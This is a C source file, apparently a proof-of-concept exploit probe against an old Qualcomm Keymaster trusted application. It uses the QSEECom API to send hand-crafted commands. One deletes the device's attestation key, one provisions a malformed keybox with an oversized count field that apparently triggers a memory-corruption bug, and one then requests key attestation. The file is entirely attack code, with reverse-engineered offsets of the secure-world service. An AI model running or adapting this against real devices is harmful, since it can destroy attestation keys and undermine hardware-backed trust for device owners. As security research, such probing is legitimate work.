/* KM4 old-TA (4.152) attestation-key provisioning PoC probe (v2, review fixes)
 * Modes (run one step at a time, each checks status and exits nonzero on failure):
 *   ver     : 0x200 get version
 *   del     : 0x20b delete attestation key (+ID), [req+4]=1
 *   prov    : 0x209 provision crafted keybox (count from argv[2], default 0x20000000)
 *   attest  : 0x115 AttestKey; generates a real EC P-256 key blob via 0x108 and
 *             passes it as slice1 + tag 0x900002c5, alg tag 0x10000002=3 (EC)
 * No "all" mode: run del -> prov -> attest manually and stop on first failure.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <dlfcn.h>

typedef int (*start_fn)(void **, char *, char *, uint32_t);
typedef int (*send_fn)(void *, void *, uint32_t, void *, uint32_t);
typedef int (*shutdown_fn)(void **);   /* int QSEECom_shutdown_app(void **handle) */

static void *h = NULL;
static send_fn qsend = NULL;

static void w32(uint8_t *p, uint32_t v){ memcpy(p, &v, 4); }
static uint32_t r32(const uint8_t *p){ uint32_t v; memcpy(&v, p, 4); return v; }

/* returns 0 on transport ok and status==0, else -1 */
static int cmd(const char *tag, uint8_t *req, uint32_t req_len, uint8_t *resp, uint32_t resp_len){
    int ret = qsend(h, req, req_len, resp, resp_len);
    uint32_t st = r32(resp);
    printf("%s: send ret=%d status=0x%08x (%d)\n", tag, ret, st, (int)st);
    if (ret != 0) return -1;
    if (st != 0) return -1;
    return 0;
}

static int do_ver(void){
    uint8_t buf[0x100]; memset(buf, 0, sizeof buf); w32(buf, 0x200);
    int ret = qsend(h, buf, 4, buf + 4, sizeof(buf) - 4);
    printf("ver: ret=%d status=%u api=%u.%u ta=%u.%u\n", ret, r32(buf+4),
           r32(buf+8), r32(buf+12), r32(buf+16), r32(buf+20));
    return (ret == 0 && r32(buf+4) == 0) ? 0 : -1;
}

static int do_del(void){
    uint8_t req[0x40]; uint8_t resp[0x40];
    memset(req, 0, sizeof req); memset(resp, 0, sizeof resp);
    w32(req, 0x20b); w32(req + 4, 1);   /* nonzero => delete attestation key + ID */
    return cmd("del(0x20b)", req, 8, resp, sizeof resp);
}

static int do_prov(uint32_t count){
    /* keyprov request layout (old TA 0x11a20):
       +0x00 cmd=0x209; keybox[0] @+4: alg(3=ECC), +0x08 offset, +0x0c ?,
             +0x10 entries_off, +0x14 data_length, +0x18 count
       +0x1c keybox[1] (same 0x18 layout; alg=0 -> invalid, stops after i=0 write)
       +0x34 ECC keybox data: +4=0x1c, +8=len1 0x40, +0xc=0x5c, +0x10=len2 0x40,
             +0x14=0x9c, +0x18=len3 0x40, blocks at +0x1c/+0x5c/+0x9c (0x40 each)
       +0x110 entries data (0x10); req_len=0x120 */
    uint8_t req[0x200]; uint8_t resp[0x40];
    memset(req, 0, sizeof req); memset(resp, 0, sizeof resp);
    uint32_t off = 0x34;
    w32(req + 0x00, 0x209);
    w32(req + 0x04, 3);          /* alg = ECC */
    w32(req + 0x08, off);
    w32(req + 0x0c, 0);
    w32(req + 0x10, 0x110);      /* entries data offset */
    w32(req + 0x14, 0x10);       /* data_length */
    w32(req + 0x18, count);      /* count -> blob+0x2b0 (EC) */
    w32(req + 0x1c, 0);          /* keybox[1].alg = 0 invalid */
    uint8_t *b = req + off;
    w32(b + 0x00, 0);
    w32(b + 0x04, 0x1c);
    w32(b + 0x08, 0x40);
    w32(b + 0x0c, 0x1c + 0x40);
    w32(b + 0x10, 0x40);
    w32(b + 0x14, 0x1c + 0x80);
    w32(b + 0x18, 0x40);
    memset(b + 0x1c, 0x41, 0x40);
    memset(b + 0x5c, 0x42, 0x40);
    memset(b + 0x9c, 0x43, 0x40);
    memset(req + 0x110, 0x44, 0x10);
    printf("prov: count=0x%08x data_len=0x10 req_len=0x120\n", count);
    return cmd("prov(0x209)", req, 0x120, resp, sizeof resp);
}

/* GenerateKey EC P-256 SIGN SHA256 via 0x108; returns blob length or 0 on failure */
static uint32_t gen_ec_blob(uint8_t *blob, uint32_t blob_cap){
    uint8_t buf[0x800]; memset(buf, 0, sizeof buf);
    uint8_t *p = buf + 12;
    w32(p, 0x10000001); w32(p+4, 2); p += 12;  /* PURPOSE=SIGN */
    w32(p, 0x10000002); w32(p+4, 3); p += 12;  /* ALGORITHM=EC */
    w32(p, 0x20000003); w32(p+4, 256); p += 12; /* KEY_SIZE=256 */
    w32(p, 0x10000005); w32(p+4, 4); p += 12;  /* DIGEST=SHA256 */
    w32(p, 0x1000000A); w32(p+4, 1); p += 12;  /* EC_CURVE=P-256 */
    w32(p, 0x800001F7); w32(p+4, 1); p += 12;  /* NO_AUTH_REQUIRED=true */
    uint32_t req_len = (uint32_t)(p - buf);
    w32(buf, 0x108); w32(buf+4, 12); w32(buf+8, 6);
    uint32_t resp_off = (req_len + 7) & ~3u;
    uint8_t *resp = buf + resp_off;
    int ret = qsend(h, buf, req_len, resp, (uint32_t)sizeof(buf) - resp_off);
    printf("gen: ret=%d status=%u\n", ret, r32(resp));
    if (ret != 0 || r32(resp) != 0) return 0;
    uint32_t boff = r32(resp + 8), blen = r32(resp + 12);
    printf("gen: blob_off=%u blob_len=%u\n", boff, blen);
    if (blen == 0 || blen > blob_cap) return 0;
    memcpy(blob, resp + boff, blen);
    return blen;
}

static int do_attest(void){
    /* 0x115 AttestKey request format (old TA 0xd4dc):
       header 0x5c: u32@+0x04=off1, u32@+0x08=len1, u32@+0x0c=off2, u32@+0x10=param_count
       (+0x14..+0x37 and +0x38..+0x5b copied out, zeros ok)
       slice1 at off1: key blob (>=0x18b bytes; parsed by 0xbf30->0xabcc)
       param table at off2: param_count x 12B {u32 tag, u32 offset, u32 length}
         - tag 0x10000002 (ALGORITHM) value 3 -> ctx+0x3c
         - tag 0x900002c5 -> ctx+0x310 (required, non-NULL)
       NOTE: 0xa484 builds the param reader with base = req+off2, pos = param_count*12,
             total = req_len-0x5c-len1; param offset is relative to req+off2 and must
             be >= param_count*12 (values after the table). */
    uint8_t blob[0x800]; memset(blob, 0, sizeof blob);
    uint32_t blen = gen_ec_blob(blob, sizeof blob);
    if (blen == 0){ printf("attest: GenerateKey failed, abort\n"); return -1; }
    printf("attest: using key blob len=%u\n", blen);

    static uint8_t req[0x2000]; static uint8_t resp[0x1000];
    memset(req, 0, sizeof req); memset(resp, 0, sizeof resp);
    uint32_t off1 = 0x5c;
    uint32_t len1 = blen;
    uint32_t off2 = (off1 + len1 + 3) & ~3u;
    uint32_t pcount = 2;
    uint32_t tbl = pcount * 12;
    uint32_t alg_off = tbl;          /* relative to off2 */
    uint32_t c5_off  = tbl + 4;
    uint32_t req_len = (off2 + c5_off + 4 + 3) & ~3u;
    if (req_len > sizeof req){ printf("attest: request too large\n"); return -1; }

    w32(req + 0x00, 0x115);
    w32(req + 0x04, off1);
    w32(req + 0x08, len1);
    w32(req + 0x0c, off2);
    w32(req + 0x10, pcount);
    memcpy(req + off1, blob, len1);
    w32(req + off2 + 0, 0x10000002); w32(req + off2 + 4, alg_off); w32(req + off2 + 8, 4);
    w32(req + off2 + alg_off, 3);
    w32(req + off2 + 12, 0x900002c5); w32(req + off2 + 16, c5_off); w32(req + off2 + 20, 4);
    w32(req + off2 + c5_off, 0);
    printf("attest: req_len=0x%x off1=0x%x len1=0x%x off2=0x%x pcount=%u\n",
           req_len, off1, len1, off2, pcount);
    return cmd("attest(0x115)", req, req_len, resp, sizeof resp);
}

int main(int argc, char **argv){
    if (argc < 2){ printf("usage: %s <ver|del|prov|attest> [count]\n", argv[0]); return 1; }
    void *lib = dlopen("/vendor/lib64/libQSEEComAPI.so", RTLD_NOW);
    if (!lib){ printf("dlopen fail: %s\n", dlerror()); return 1; }
    start_fn qstart = (start_fn)dlsym(lib, "QSEECom_start_app");
    qsend = (send_fn)dlsym(lib, "QSEECom_send_cmd");
    shutdown_fn qstop = (shutdown_fn)dlsym(lib, "QSEECom_shutdown_app");
    if (!qstart || !qsend){ printf("dlsym fail\n"); return 1; }
    const char *name = getenv("TA_NAME"); if (!name) name = "keymaster64";
    int ret = qstart(&h, "/vendor/firmware_mnt/image", (char*)name, 0xa000);
    printf("start %s ret=%d h=%p\n", name, ret, h);
    if (ret) return 2;
    const char *mode = argv[1];
    uint32_t count = argc > 2 ? (uint32_t)strtoul(argv[2], NULL, 0) : 0x20000000u;
    int rc;
    if (!strcmp(mode, "ver")) rc = do_ver();
    else if (!strcmp(mode, "del")) rc = do_del();
    else if (!strcmp(mode, "prov")) rc = do_prov(count);
    else if (!strcmp(mode, "attest")) rc = do_attest();
    else { printf("unknown mode %s\n", mode); rc = -1; }
    if (qstop){ int s = qstop(&h); printf("shutdown ret=%d\n", s); }
    printf("mode %s rc=%d\n", mode, rc);
    return rc == 0 ? 0 : 3;
}
